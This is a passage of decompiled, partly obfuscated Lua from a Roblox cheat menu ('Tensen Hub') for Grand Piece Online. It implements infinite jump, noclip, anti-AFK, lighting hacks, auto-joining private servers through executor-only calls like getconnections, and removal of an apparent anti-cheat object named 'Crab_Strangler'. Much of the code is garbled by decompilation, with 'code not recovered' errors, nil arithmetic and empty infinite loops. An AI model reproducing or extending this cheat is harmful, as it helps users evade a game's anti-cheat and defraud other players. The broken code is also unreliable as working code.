		Description = "Delay between air jumps",
		Min = 50,
		Max = 1000,
		Suffix = "ms",
		Default = r7_35(r9_24),
		Flag = "FakeGeppoCooldownSlider",
		Callback = function(fakeGeppoCooldown)
			getgenv().FakeGeppoCooldown = fakeGeppoCooldown / 1000
			if r71_1 then
				r71_1()
				return
			end
		end,
	})
	r2_129 = getgenv()
	r4_74 = getgenv().FakeGeppoKey
	if not (r4_74) then
		r9_24 = nil - nil
		r4_74 = Enum.KeyCode.U
	end
	r2_129.FakeGeppoKey = r4_74
	local r11_17 = function(s5)
		local fakeGeppoToggleUI = getgenv().FakeGeppoToggleUI
		local s2
		local function fab_8()
			return function()
				if r166(4481) >= 285 then
					fakeGeppoToggleUI:Set(s2)
					return
				end
				while true do
				end
			end
		end
		local function updateFakeGeppo()
			if fakeGeppoToggleUI.Set then
				pcall(fab_8())
				getgenv().FakeGeppo = s2
				if r71_1 then
					r71_1()
					return s2
				end
				return s2
			end
			getgenv().FakeGeppo = s2
			if r71_1 then
				r71_1()
				return s2
			end
			return s2
		end
		if s5 ~= nil then
			s2 = s5 == true
			if fakeGeppoToggleUI then
				return updateFakeGeppo()
			end
			getgenv().FakeGeppo = s2
			if r71_1 then
				r71_1()
				return s2
			end
			return s2
		end
		if not (r66_1) then return end
		local s12 = getgenv().FakeGeppo == true
		if fakeGeppoToggleUI then
			if fakeGeppoToggleUI.Get then
				local s2_1, s3 = pcall(function()
					return fakeGeppoToggleUI:Get()
				end)
				if s2_1 then
					s12 = boolOrKeep(s3, s12)
				end
				s2 = not s12 == true
				if fakeGeppoToggleUI.Set then
					pcall(fab_8())
					getgenv().FakeGeppo = s2
					if r71_1 then
						r71_1()
						return s2
					end
					return s2
				end
				getgenv().FakeGeppo = s2
				if r71_1 then
					r71_1()
					return s2
				end
				return s2
			end
			s5 = not s12
			s2 = s5 == true
			if fakeGeppoToggleUI then
				return updateFakeGeppo()
			end
			getgenv().FakeGeppo = s2
			if r71_1 then
				r71_1()
				return s2
			end
			return s2
		end
		s2 = not s12 == true
		if fakeGeppoToggleUI then
			return updateFakeGeppo()
		end
		getgenv().FakeGeppo = s2
		if r71_1 then
			r71_1()
			return s2
		end
		return s2
	end
	r106_1:AddKeybind({
		Name = "Infinite Jump Key",
		Description = "Press to turn Infinite Jump on and off. Esc clears it",
		Default = getgenv().FakeGeppoKey,
		Flag = "FakeGeppoKey",
		Callback = function(fakeGeppoKey)
			getgenv().FakeGeppoKey = fakeGeppoKey
		end,
		OnPress = function()
			local s5 = r11_17()
			local s3 = r104_4
			local notify = r104_4.Notify
			local s6 = { Title = "Infinite Jump" }
			local s10
			if s5 then
				s10 = "on" or "off"
			else
				s10 = "off"
			end
			s6.Content = s10
			local s5_1
			if s5 then
				s5_1 = "success"
			else
				s5_1 = "info"
			end
			s6.Type = s5_1
			s6.Duration = 2
			notify(s3, s6)
		end,
	})
	r125_2("Infinite Jump", 437657400, function()
		return getgenv().FakeGeppoKey
	end, function()
		return getgenv().FakeGeppo == true
	end)
	r2_130 = getgenv
	r3_100 = not not r8_60
end
while true do
	if r36_1 ~= "workspace" then
		local returned667 = false
		while true do
			while true do
				if r83 <= r0 then
					break
				end
			end
			r0_1 = r68_1 / r3_100
			if nil ~= 0 then
				if not (r20_3 < r2_130) then
					return (nil )(table.unpack(r29_2, 1, r29_2.n))
				end
			else
			end
			while true do
				if r27_5 ~= "AddToggle" then
					if not (r20_3 < r2_130) then
						return (nil )(table.unpack(r29_2, 1, r29_2.n))
					end
					continue
				else
					if r115_1 ~= "workspace" then
						error("code not recovered")
					else
						r1 = r29_2 / r0_1
					end
					while true do
						while true do
							r0 = nil / nil
							if r9_24 <= nil then
								break
							end
						end
						if not (r83 <= r0) then
							break
						end
						if r9_24 <= nil then
							returned667 = true
							break
						end
					end
				end
				break
			end
			if returned667 then
				break
			end
		end
	else
		if r2_130.TweenWalkAnim == r0 then
			getgenv().TweenWalkAnim = true
		end
		r106_1:AddToggle({
			Name = "Walk Animation On Tweens",
			Description = "Show walking animations during travel",
			Default = getgenv().TweenWalkAnim == true,
			Flag = "TweenWalkAnimToggle",
			Callback = function(tweenWalkAnim)
				getgenv().TweenWalkAnim = tweenWalkAnim
				if r71_1 then
					r71_1()
					return
				end
			end,
		})
		r107_1:AddToggle({
			Name = "No Screen Shake",
			Description = "Stop the camera shaking from hits and skills",
			Default = getgenv().NoScreenShake == true,
			Flag = "NoScreenShakeToggle",
			Callback = function(noScreenShake)
				getgenv().NoScreenShake = noScreenShake
				if getgenv().RefreshNoScreenShake then
					getgenv().RefreshNoScreenShake()
				end
				if r71_1 then
					r71_1()
					return
				end
			end,
		})
		r3_101 = getgenv()
		r128_2 = r106_1
		r2_131 = r106_1.AddToggle
		r129_2 = {
			Name = "Noclip(No Longer Work)",
			Description = "Walk through walls (no longer works)",
		}
		r129_2.Default = getgenv().Noclip or false
		r129_2.Flag = "NoclipToggle"
		r129_2.Callback = function(s37)
			getgenv().Noclip = s37
			if r71_1 then
				r71_1()
				return
			end
		end
		r3_101.NoclipToggleUI = r2_131(r128_2, r129_2)
		r2_132 = getgenv()
		r4_76 = getgenv().NoclipKey
		if not (r4_76) then
			r4_76 = Enum.KeyCode.N
		end
		r2_132.NoclipKey = r4_76
		local r12_12 = function(s31)
			local noclipToggleUI = getgenv().NoclipToggleUI
			local s2
			local function set2()
				if noclipToggleUI.Set then
					pcall(function()
						noclipToggleUI:Set(s2)
					end)
				end
			end
			if s31 ~= nil then
				s2 = s31 == true
				if noclipToggleUI then
					set2()
				end
			else
				local s7 = getgenv().Noclip == true
				if noclipToggleUI then
					if noclipToggleUI.Get then
						local s2_1, s3_1 = pcall(function()
							return noclipToggleUI:Get()
						end)
						if s2_1 then
							s7 = boolOrKeep(s3_1, s7)
						end
						s2 = not s7 == true
						if noclipToggleUI.Set then
							pcall(function()
								noclipToggleUI:Set(s2)
							end)
						end
					else
						s31 = not s7
						s2 = s31 == true
						if noclipToggleUI then
							set2()
						end
					end
				else
					s2 = not s7 == true
					if noclipToggleUI then
						set2()
					end
				end
			end
			getgenv().Noclip = s2
			if r71_1 then
				r71_1()
				return s2
			end
			return s2
		end
		r106_1:AddKeybind({
			Name = "Noclip Key",
			Description = "Press to turn Noclip on and off. Esc clears it",
			Default = getgenv().NoclipKey,
			Flag = "NoclipKey",
			Callback = function(noclipKey)
				getgenv().NoclipKey = noclipKey
			end,
			OnPress = function()
				local s5 = r12_12()
				local s3 = r104_4
				local notify = r104_4.Notify
				local s6 = { Title = "Noclip" }
				local s10
				if s5 then
					s10 = "on" or "off"
				else
					s10 = "off"
				end
				s6.Content = s10
				local s5_1
				if s5 then
					s5_1 = "success"
				else
					s5_1 = "info"
				end
				s6.Type = s5_1
				s6.Duration = 2
				notify(s3, s6)
			end,
		})
		r125_2("Noclip", nil - 3316751021, function()
			return getgenv().NoclipKey
		end, function()
			return getgenv().Noclip == true
		end)
		r117_1:AddSection("Performance")
		r3_102 = getgenv()
		r128_3 = r117_1
		r2_133 = r117_1.AddToggle
		r129_3 = { Name = "FPS Boost", Description = "Reduce visual effects for better FPS" }
		r129_3.Default = getgenv().FPSBoost or false
		r129_3.Flag = "FPSBoostToggle"
		r129_3.Callback = function(s13)
			getgenv().FPSBoost = s13
			if getgenv().RefreshFPSBoost then
				if r65_1 < 7701 then
					while true do
					end
				else
					getgenv().RefreshFPSBoost()
				end
			end
			if r71_1 then
				r71_1()
				return
			end
		end
		r3_102.FPSBoostToggleUI = r2_133(r128_3, r129_3)
		r117_1:AddToggle({
			Name = "FPS Boost - Strip Textures",
			Description = "Simplify map textures for better FPS. Turns FPS Boost on with it",
			Default = getgenv().FPSBoostTextures or false,
			Flag = "FPSBoostTexturesToggle",
			Callback = function(fPSBoostTextures)
				getgenv().FPSBoostTextures = fPSBoostTextures
				if fPSBoostTextures and getgenv().FPSBoost ~= true then
					getgenv().FPSBoost = true
					local fPSBoostToggleUI = getgenv().FPSBoostToggleUI
					if fPSBoostToggleUI and fPSBoostToggleUI.Set then
						pcall(function()
							fPSBoostToggleUI:Set(true)
						end)
					end
				end
				if getgenv().RefreshFPSBoost then
					getgenv().RefreshFPSBoost()
				end
				if r71_1 then
					r71_1()
					return
				end
			end,
		})
		r117_1:AddParagraph({
			Title = "About FPS Boost",
			Text = "Allow a few seconds to apply. Turning it off restores visuals. Strip Textures turns FPS Boost on with it.",
		})
		r117_1:AddSection("Session")
		r117_1:AddToggle({
			Name = "Anti AFK",
			Description = "Prevent being kicked for being idle",
			Default = getgenv().AntiAFK or false,
			Flag = "AntiAFKToggle",
			Callback = function(antiAFK)
				getgenv().AntiAFK = antiAFK
				if antiAFK then
					if not getgenv()._AntiAFKConn then
						local s4 = getgenv()
						local idled = game:GetService("Players").LocalPlayer.Idled
						local s11_1 = function()
							pcall(function()
								local virtualUser = game:GetService("VirtualUser")
								virtualUser:Button2Down(Vector2.new(0, 0), workspace.CurrentCamera.CFrame)
								task.wait(0.05)
								virtualUser:Button2Up(Vector2.new(0, 0), workspace.CurrentCamera.CFrame)
							end)
						end
						s4._AntiAFKConn = idled:Connect(s11_1)
					end
				elseif getgenv()._AntiAFKConn then
					pcall(function()
						getgenv()._AntiAFKConn:Disconnect()
					end)
					getgenv()._AntiAFKConn = nil
				end
				if r71_1 then
					r71_1()
					return
				end
			end,
		})
		r117_1:AddButton({
			Name = "Server Hop",
			Description = "Teleport to a new server of this place",
			Callback = function()
				pcall(function()
					game:GetService("TeleportService"):Teleport(game.PlaceId)
				end)
			end,
		})
		r117_1:AddSection("Interface")
		r2_136 = getgenv()
		r4_79 = getgenv().MenuToggleKey
		if not (r4_79) then
			r4_79 = Enum.KeyCode.RightControl
		end
		r2_136.MenuToggleKey = r4_79
		r117_1:AddKeybind({
			Name = "Toggle Menu Key",
			Description = "Menu shortcut. Esc clears it",
			Default = getgenv().MenuToggleKey,
			Flag = "MenuToggleKey",
			Callback = function(menuToggleKey)
				getgenv().MenuToggleKey = menuToggleKey
			end,
			OnPress = function()
				r104_4:ToggleUI()
			end,
		})
		local r128_4 = function()
			return getgenv().MenuToggleKey
		end
		r125_2("Toggle Menu", 437657400, r128_4)
		if getgenv().ShowKeybindHud == r0 then
			if r164(3249) < 8997 then
				getgenv().ShowKeybindHud = true
			else
				while true do
				end
			end
		end
		r117_1:AddToggle({
			Name = "Show Keybind List",
			Description = "A small panel listing your keybinds. Drag it anywhere",
			Default = getgenv().ShowKeybindHud ~= false,
			Flag = "ShowKeybindHudToggle",
			Callback = function(showKeybindHud)
				getgenv().ShowKeybindHud = showKeybindHud
				if getgenv().RefreshKeybindHud then
					getgenv().RefreshKeybindHud()
				end
				if r71_1 then
					r71_1()
				end
				if not (r64_1 <= 4191) then
					return
				end
				while true do
				end
			end,
		})
		r117_1:AddToggle({
			Name = "Lock Keybind List",
			Description = "Stop the panel from moving when you click it",
			Default = getgenv().KeybindHudLocked == true,
			Flag = "KeybindHudLockedToggle",
			Callback = function(keybindHudLocked)
				getgenv().KeybindHudLocked = keybindHudLocked
				if r71_1 then
					r71_1()
					return
				end
			end,
		})
		r117_1:AddButton({
			Name = "Reset Keybind List Position",
			Description = "Put the panel back on the left",
			Callback = function()
				if getgenv().ResetKeybindHudPos then
					getgenv().ResetKeybindHudPos()
					return
				end
			end,
		})
		r117_1:AddSection("Streamer Mode")
		r117_1:AddToggle({
			Name = "Streamer Mode",
			Description = "Cover up names on screen while you record",
			Default = getgenv().StreamerMode == true,
			Flag = "StreamerModeToggle",
			Callback = function(streamerMode)
				getgenv().StreamerMode = streamerMode
				if getgenv().RefreshStreamerMode then
					getgenv().RefreshStreamerMode()
				end
				if r71_1 then
					r71_1()
					return
				end
			end,
		})
		r117_1:AddToggle({
			Name = "Hide My Name",
			Description = "Your username and display name, everywhere they show",
			Default = getgenv().StreamerHideMe ~= false,
			Flag = "StreamerHideMeToggle",
			Callback = function(streamerHideMe)
				getgenv().StreamerHideMe = streamerHideMe
				if getgenv().RefreshStreamerMode then
					getgenv().RefreshStreamerMode()
				end
				if r71_1 then
					r71_1()
					return
				end
			end,
		})
		r117_1:AddToggle({
			Name = "Hide Everyone Else",
			Description = "Every other player in the server as well",
			Default = getgenv().StreamerHideAll == true,
			Flag = "StreamerHideAllToggle",
			Callback = function(streamerHideAll)
				getgenv().StreamerHideAll = streamerHideAll
				if getgenv().RefreshStreamerMode then
					getgenv().RefreshStreamerMode()
				end
				if r71_1 then
					r71_1()
					return
				end
			end,
		})
		r117_1:AddInput({
			Name = "My Name Shows As",
			Description = "What your name is replaced with",
			Default = tostring(getgenv().StreamerMaskMe or "You"),
			Placeholder = "You",
			Flag = "StreamerMaskMeInput",
			Callback = function(streamerMaskMe)
				local s1_1 = tostring(streamerMaskMe or "")
				local s3 = getgenv()
				if s1_1 ~= "" then
					s1_1 = s1_1 or "You"
				else
					s1_1 = "You"
				end
				s3.StreamerMaskMe = s1_1
				if getgenv().RefreshStreamerMode then
					getgenv().RefreshStreamerMode()
				end
				if r71_1 then
					r71_1()
					return
				end
			end,
		})
		r117_1:AddInput({
			Name = "Others Show As",
			Description = "What everyone else's name is replaced with",
			Default = tostring(getgenv().StreamerMaskOther or "Player"),
			Placeholder = "Player",
			Flag = "StreamerMaskOtherInput",
			Callback = function(streamerMaskOther)
				local s1_1 = tostring(streamerMaskOther or "")
				local s2 = getgenv()
				if s1_1 ~= "" then
					s1_1 = s1_1 or "Player"
				else
					s1_1 = "Player"
				end
				s2.StreamerMaskOther = s1_1
				if getgenv().RefreshStreamerMode then
					getgenv().RefreshStreamerMode()
				end
				if r71_1 then
					r71_1()
					return
				end
			end,
		})
		r117_1:AddParagraph({
			Title = "What it covers",
			Text = "Name tags, the party list, the player list, chat, the Roblox leaderboard, this menu and the ESP. Nothing is destroyed - turning it off puts every name back.",
		})
		r117_1:AddDropdown({
			Name = "Theme",
			Description = "Colour theme of this menu",
			Options = { "Dark", "Light", "OLED" },
			Default = "Dark",
			Flag = "UITheme",
			Callback = function(uITheme)
				r27_5:SetTheme(uITheme)
			end,
		})
		r117_1:AddButton({
			Name = "Hide Menu",
			Description = "Hide the menu. Use your shortcut to reopen it",
			Callback = function()
				r104_4:ToggleUI()
			end,
		})
		r118_1:AddSection("World")
		r118_1:AddToggle({
			Name = "No Fog",
			Description = "Remove world fog completely",
			Default = getgenv().NoFog or false,
			Flag = "NoFogToggle",
			Callback = function(noFog)
				getgenv().NoFog = noFog
				local lighting = game:GetService("Lighting")
				if noFog then
					local fogEnd = lighting.FogEnd
					getgenv()._NoFogOrigFogEnd = fogEnd
					local fogStart = lighting.FogStart
					getgenv()._NoFogOrigFogStart = fogStart
					lighting.FogEnd = 1e10
					lighting.FogStart = 0
				else
					lighting.FogEnd = getgenv()._NoFogOrigFogEnd or 100000
					lighting.FogStart = getgenv()._NoFogOrigFogStart or 0
				end
				if r71_1 then
					r71_1()
					return
				end
			end,
		})
		r3_108 = r118_1
		r2_140 = r118_1.AddToggle
		r4_83 = {
			Name = "Fullbright",
			Description = "Remove dark areas and make everything fully lit",
		}
		r4_83.Default = getgenv().Fullbright or false
		r4_83.Flag = "FullbrightToggle"
		r4_83.Callback = function(s15)
			getgenv().Fullbright = s15
			local lighting = game:GetService("Lighting")
			if s15 then
				local brightness = lighting.Brightness
				getgenv()._FBOrigBrightness = brightness
				local ambient = lighting.Ambient
				getgenv()._FBOrigAmbient = ambient
				local outdoorAmbient = lighting.OutdoorAmbient
				getgenv()._FBOrigOutdoorAmbient = outdoorAmbient
				lighting.Brightness = 8
				lighting.Ambient = Color3.fromRGB(178, 178, 178)
				lighting.OutdoorAmbient = Color3.fromRGB(178, 178, 178)
			else
				local fBOrigBrightness = getgenv()._FBOrigBrightness
				if fBOrigBrightness then
					lighting.Brightness = fBOrigBrightness
				else
					lighting.Brightness = 1
				end
				local fBOrigAmbient = getgenv()._FBOrigAmbient
				if fBOrigAmbient then
					lighting.Ambient = fBOrigAmbient
				else
					lighting.Ambient = Color3.fromRGB(127, 127, 127)
				end
				lighting.OutdoorAmbient = getgenv()._FBOrigOutdoorAmbient or Color3.fromRGB(127, 127, 127)
			end
			if r71_1 then
				r71_1()
				return
			end
		end
		r2_140(r3_108, r4_83)
		r118_1:AddToggle({
			Name = "No Shadows",
			Description = "Disable all dynamic shadows",
			Default = getgenv().NoShadows or false,
			Flag = "NoShadowsToggle",
			Callback = function(noShadows)
				getgenv().NoShadows = noShadows
				game:GetService("Lighting").GlobalShadows = not noShadows
				if r71_1 then
					r71_1()
					return
				end
			end,
		})
		r118_1:AddSection("Camera")
		r8_66 = math.floor
		r9_25 = tonumber(getgenv().CustomFOV) or 70
		r118_1:AddSlider({
			Name = "Field of View",
			Description = "Camera zoom angle. Default is 70",
			Min = 20,
			Max = 120,
			Default = r8_66(r9_25),
			Flag = "CustomFOVSlider",
			Callback = function(customFOV)
				getgenv().CustomFOV = customFOV
				pcall(function()
					workspace.CurrentCamera.FieldOfView = customFOV
				end)
				if r71_1 then
					r71_1()
					return
				end
			end,
		})
		r3_111 = r118_1
		r2_143 = r118_1.AddToggle
		r6_76 = { Name = "No Zoom Cap", Description = "Remove the maximum camera zoom distance" }
		r6_76.Default = getgenv().NoZoomCap or false
		r6_76.Flag = "NoZoomCapToggle"
		r6_76.Callback = function(s6)
			getgenv().NoZoomCap = s6
			pcall(function()
				local localPlayer = game:GetService("Players").LocalPlayer
				local r2 = s6 and 1000
				if r2 then
					localPlayer.CameraMaxZoomDistance = r2
					return
				end
			end)
			if r71_1 then
				r71_1()
				return
			end
		end
		r2_143(r3_111, r6_76)
		r118_1:AddSection("Time")
		r2_144 = not not r4_83
		if not (r2_144) then
			while true do
				r11_18 = 0
				while true do
					r2_144.ClimbScanRejected = r11_18 + 1
					while true do
						while true do
							while true do
								while true do
									while true do
										if not ((r4_83 % 512 ~= 0) or not (r10_20 < os.clock())) then
											task.wait()
											r10_20 = os.clock() + 0.002
										end
										if R_0 <= 0 then
											if not (v_0 >= q_0) then
												error("code not recovered")
											end
										else
											if not (v_0 <= q_0) then
												error("code not recovered")
											end
										end
										r4_83 = v_0
										r139 = r9_25[r4_83]
										if type(r139) == "table" then
											break
										end
									end
									if rawget(r139, "Handler") then
										break
									end
								end
								if rawget(r139, "Utils") then
									break
								end
							end
							if rawget(r139, "ClimbingObject") then
								break
							end
						end
						if not (r29_2[r139]) then
							break
						end
					end
					r29_2[r139] = true
					if r6_76(r139) then
						error("code not recovered")
					end
					r2_144 = getgenv()
					r11_18 = getgenv().ClimbScanRejected
					if not (r11_18) then
						break
					end
				end
			end
		end
		r118_1:AddToggle({
			Name = "Custom Time",
			Description = "Lock the world clock to the time set below",
			Default = getgenv().CustomTimeEnabled or false,
			Flag = "CustomTimeToggle",
			Callback = function(customTime)
				getgenv().CustomTimeEnabled = customTime
				if customTime then
					pcall(function()
						game:GetService("Lighting").ClockTime = tonumber(getgenv().CustomTimeOfDay) or 14
					end)
				end
				if r71_1 then
					r71_1()
					return
				end
			end,
		})
		r118_1:AddSlider({
			Name = "Time of Day",
			Description = "World clock hour (0 = midnight, 12 = noon, 14 = day)",
			Min = 0,
			Max = 24,
			Default = math.floor(tonumber(getgenv().CustomTimeOfDay) or 14),
			Flag = "TimeOfDaySlider",
			Callback = function(timeOfDay)
				getgenv().CustomTimeOfDay = timeOfDay
				if getgenv().CustomTimeEnabled then
					pcall(function()
						game:GetService("Lighting").ClockTime = timeOfDay
					end)
				end
				if r71_1 then
					r71_1()
					return
				end
			end,
		})
		r27_5.ConfigFolder = "Tensen Hub/Configs"
		pcall(function()
			if isfolder("Tensen Hub/Configs") then
				return
			end
			makefolder("Tensen Hub/Configs")
		end)
		r8_69 = function()
			local s2, s3 = pcall(function()
				if isfile("Tensen Hub/Configs/autoload.txt") then
					return readfile("Tensen Hub/Configs/autoload.txt")
				end
			end)
			if s2 and type(s3) == "string" then
				if s3 ~= "" then
					return s3
				end
				return nil
			end
			return nil
		end
		r9_26 = function(arg1)
			return (tostring(arg1 or ""):gsub("[^%w%-_ ]", ""))
		end
		r13_13 = r9_26("GrandPieceOnline" .. tostring(game:GetService("Players").LocalPlayer.Name))
		r1_1 = r1 + nil
		if getgenv().AutoSave == r0 then
			getgenv().AutoSave = true
		end
		if getgenv().AutoLoad == r0 then
			getgenv().AutoLoad = true
		end
		r71_1 = function()
			if getgenv().AutoSave ~= false then
				return
			end
		end
		local r15_15 = function()
			local s4 = r27_5:ListConfigs()
			table.sort(s4)
			if #s4 ~= 0 then
				return s4
			end
			return { "None" }
		end
		r16_29 = ""
		r17_11 = r0
		r3_116 = r0
		r4_86 = r0
		r18_7 = function()
			local s3 = r15_15()
			pcall(function()
				r3_116:SetOptions(s3)
			end)
			if table.find(s3, r17_11) then
				return
			end
			local s2
			if s3[1] ~= "None" then
				s2 = s3[1] or nil
			else
				s2 = nil
				r17_11 = s2
				return
			end
			r17_11 = s2
		end
		r19_5 = function()
			local s2 = r8_69()
			pcall(function()
				local t4 = r4_86
				local t3 = r4_86.Set
				local t6
				if s2 then
					t6 = "Autoloads " .. s2 .. " when the script runs" or "Nothing autoloads"
				else
					t6 = "Nothing autoloads"
					t3(t4, t6)
					return
				end
				t3(t4, t6)
			end)
		end
		r20_4 = function(arg1, arg2, s33)
			r104_4:Notify({ Title = arg1, Content = arg2, Type = s33 or "info", Duration = 3 })
		end
		r119_1:AddSection("Config")
		r119_1:AddInput({
			Name = "Config Name",
			Description = "Name for your saved settings",
			Default = "",
			Placeholder = "My Config",
			Callback = function(s16)
				r16_29 = r9_26(s16)
			end,
		})
		r127_3 = r119_1:AddDropdown({
			Name = "Select Config",
			Description = "Choose a saved config",
			Options = r15_15(),
			Default = r15_15()[1],
			Callback = function(s4)
				if type(s4) ~= "table" then
					if not (s4) then
						s4 = nil
						r17_11 = s4
						return
					end
					if s4 == "None" then
						s4 = nil
					end
				else
					s4 = s4[1]
					if not (s4) then
						s4 = nil
						r17_11 = s4
						return
					end
					if s4 == "None" then
						s4 = nil
						r17_11 = s4
						return
					end
				end
				r17_11 = s4
			end,
		})
		r3_116 = r127_3
		r2_150 = r15_15()[1]
		if (r2_150 ~= "None") and (r2_150) then
			r17_11 = r2_150
		else
			r17_11 = r0
		end
		r119_1:AddButton({
			Name = "Save Config",
			Description = "Save current settings",
			Primary = true,
			Callback = function()
				local s7 = r16_29
				if r27_5:SaveConfig(s7) then
					r18_7()
					r17_11 = s7
					pcall(function()
						r3_116:Set(s7)
					end)
					r20_4("Config", "Saved " .. s7, "success")
					return
				end
				r20_4("Config", "Could not save " .. s7, "error")
			end,
		})
		r119_1:AddButton({
			Name = "Load Config",
			Description = "Load the selected config",
			Callback = function()
				if r27_5:LoadConfig(r17_11) then
					if r71_1 then
						r71_1()
					end
					r20_4("Config", "Loaded " .. r17_11, "success")
					return
				end
				r20_4("Config", "Could not load " .. r17_11, "error")
			end,
		})
		r119_1:AddButton({
			Name = "Delete Config",
			Description = "Delete the selected config",
			Callback = function()
				local s8 = r17_11
				if r27_5:DeleteConfig(s8) then
					if r8_69() == s8 then
						pcall(delfile, "Tensen Hub/Configs/autoload.txt")
						r19_5()
					end
					r18_7()
					r20_4("Config", "Deleted " .. s8, "success")
					return
				end
				r20_4("Config", "Could not delete " .. s8, "error")
			end,
		})
		r119_1:AddButton({
			Name = "Refresh List",
			Description = "Reload the list of saved configs",
			Callback = function()
				r18_7()
				r20_4("Config", "List refreshed", "info")
			end,
		})
		r119_1:AddSection("Autoload")
		r119_1:AddButton({
			Name = "Set As Autoload",
			Description = "Load this config on startup",
			Callback = function()
				local s5 = pcall(writefile, "Tensen Hub/Configs/autoload.txt", r17_11)
				r19_5()
				local s7, s8
				local function computeResult2()
					s7 = "Could not set the autoload"
					if s5 then
						s8 = "success"
						r20_4("Config", s7, s8)
						return 3
					end
					s8 = "error"
				end
				if s5 then
					s7 = r17_11 .. " will autoload"
					if s7 then
						s8 = "success"
					else
						local exitBranch = computeResult2()
						if exitBranch == 3 then
							return
						end
					end
				else
					local exitBranch = computeResult2()
					if exitBranch == 3 then
						return
					end
				end
				r20_4("Config", s7, s8)
			end,
		})
		r119_1:AddButton({
			Name = "Clear Autoload",
			Description = "Clear the startup config",
			Callback = function()
				pcall(delfile, "Tensen Hub/Configs/autoload.txt")
				r19_5()
				r20_4("Config", "Autoload cleared", "info")
				if not (r64_1 <= 4203) then
					return
				end
				while true do
				end
			end,
		})
		r119_1:AddToggle({
			Name = "Auto Save",
			Description = "Automatically keep your settings saved to " .. r13_13,
			Default = getgenv().AutoSave ~= false,
			Flag = "AutoSaveToggle",
			Callback = function(autoSave)
				getgenv().AutoSave = autoSave
				if autoSave then
					pcall(function()
						r27_5:SaveConfig(r13_13)
					end)
				end
				if r71_1 then
					r71_1()
					return
				end
			end,
		})
		r119_1:AddToggle({
			Name = "Auto Load",
			Description = "Automatically load " .. r13_13 .. " when the script runs",
			Default = getgenv().AutoLoad ~= false,
			Flag = "AutoLoadToggle",
			Callback = function(autoLoad)
				getgenv().AutoLoad = autoLoad
				if r71_1 then
					r71_1()
					return
				end
			end,
		})
		r4_86 = r119_1:AddParagraph({ Title = "Autoload", Text = "Nothing autoloads" })
		r19_5()
		r2_151 = r8_69()
		local function fab_11()
			return function()
				task.wait(1)
				if r27_5:LoadConfig(r2_151) then
					if r71_1 then
						r71_1()
					end
					r20_4("Config", "Autoloaded " .. r2_151, "success")
					return
				end
				r20_4("Config", "Autoload config " .. r2_151 .. " is missing", "warning")
			end
		end
		if not (r2_151) and getgenv().AutoLoad ~= false then
			r2_151 = r13_13
		end
		if r2_151 then
			local r6_77 = false
			pcall(function()
				r6_77 = isfile("Tensen Hub/Configs/" .. r2_151 .. ".json")
			end)
			if r6_77 then
				task.spawn(fab_11())
			end
		end
		break
	end
end
task.spawn(function()
	while true do
		task.wait(60)
		if getgenv().AutoSave ~= false then
			pcall(function()
				r27_5:SaveConfig(r13_13)
			end)
		end
	end
end)
r104_4:Notify({
	Title = "Tensen Hub",
	Content = "Loaded. Press your Toggle Menu Key (RightControl by default) to hide or show the menu.",
	Type = "success",
	Duration = 5,
})
task.wait(5)
r130_2 = game:GetService("ReplicatedStorage")
r131_1 = r130_2:FindFirstChild("Crab_Strangler")
if r131_1 then
	r131_1:Destroy()
end
task.wait(0.1)
local players = game:GetService("Players")
local runService = game:GetService("RunService")
game:GetService("StarterGui")
local r21_7 = cloneref(Instance.new("VirtualInputManager"))
r22_3 = players.LocalPlayer
r2_155 = r22_3.Character
if r2_155 then
	r23_3 = r2_155
else
	r23_3 = r22_3.CharacterAdded:Wait()
end
local humanoidRootPart = r23_3:WaitForChild("HumanoidRootPart")
local humanoid = r23_3:WaitForChild("Humanoid")
local playerGui = r22_3:WaitForChild("PlayerGui")
local httpService = game:GetService("HttpService")
local playerGui = r22_3:WaitForChild("PlayerGui")
r24_2 = function(r21, r22)
	local r2 = function()
		pcall(function()
			game:GetService("ReplicatedStorage"):FindFirstChild("Events").reserved:InvokeServer(r21)
		end)
	end
	task.spawn(r2)
	task.wait(2)
	if r22 ~= "First Sea" and r22 ~= "Second Sea" then
		local localPlayer = game:GetService("Players").LocalPlayer
		for _, r3_1 in ipairs(getconnections(localPlayer:WaitForChild("PlayerGui"):WaitForChild("chooseType"):WaitForChild("Frame"):WaitForChild("Options"):WaitForChild(r22).MouseButton1Click)) do
			r3_1:Fire()
		end
		return
	end
	local localPlayer = game:GetService("Players").LocalPlayer
	for _, r6_1 in ipairs(getconnections(localPlayer:WaitForChild("PlayerGui"):WaitForChild("chooseType"):WaitForChild("Frame"):WaitForChild("Options"):WaitForChild("Regular").MouseButton1Click)) do
		r6_1:Fire()
	end
	task.wait(2)
	local main = game:GetService("Players").LocalPlayer:WaitForChild("PlayerGui"):WaitForChild("ConfirmationPrompt"):WaitForChild("Main")
	for _, r10_1 in ipairs(getconnections(main:WaitForChild("OptionsFrame"):WaitForChild(r22).MouseButton1Click)) do
		r10_1:Fire()
	end
end
if game.PlaceId == 1730877806 then
	task.spawn(function()
		while task.wait() do
			if getgenv().AutoJoinPrivateServer and getgenv().PrivateServerCode and getgenv().WherePrivateServer then
				r24_2(getgenv().PrivateServerCode, getgenv().WherePrivateServer)
				task.wait(8)
			end
		end
	end)
end
r25_6 = function(r36)
	if not (r36) then return end
	if r36:IsA("ScreenGui") then
		r36.Enabled = false
	elseif r36:IsA("GuiObject") then
		r36.Visible = false
	end
	if r36:IsA("Sound") then
		r36.Volume = 0
		r36:Stop()
	end
	for _, r3_1 in ipairs(r36:GetDescendants()) do
		if r3_1:IsA("Sound") then
			r3_1.Volume = 0
			r3_1:Stop()
		elseif r3_1:IsA("GuiObject") then
			r3_1.Visible = false
		elseif r3_1:IsA("ScreenGui") then
			r3_1.Enabled = false
		end
	end
	return
end
task.spawn((function(upv2, upv3)
	return function(...)
		while true do
			local notifications = upv2:FindFirstChild("Notifications")
			if notifications then
				for _, r4_1 in ipairs(notifications:GetDescendants()) do
					if not (r4_1:IsA("TextLabel")) then continue end
					local r15 = string.lower(r4_1.Text)
					if not r15:find("climb") and not r15:find("cd") and not r15:find("error") then
						continue
					end
					local r11_3
					if r4_1.Parent and r4_1.Parent ~= notifications then
						if r4_1.Parent:IsA("GuiObject") then
							r11_3 = r4_1.Parent or r4_1
						else
							r11_3 = r4_1
							r11_3:Destroy()
							continue
						end
					else
						r11_3 = r4_1
						r11_3:Destroy()
						continue
					end
					r11_3:Destroy()
				end
			end
			local modules = game:GetService("ReplicatedStorage"):FindFirstChild("Modules")
			if modules and modules:FindFirstChild("Client") and modules.Client:FindFirstChild("Notification") then
				local notification = modules.Client.Notification
				local redText4 = notification:FindFirstChild("RedText4")
				if redText4 then
					upv3(redText4)
				end
			end
			task.wait(0.3)
		end
	end
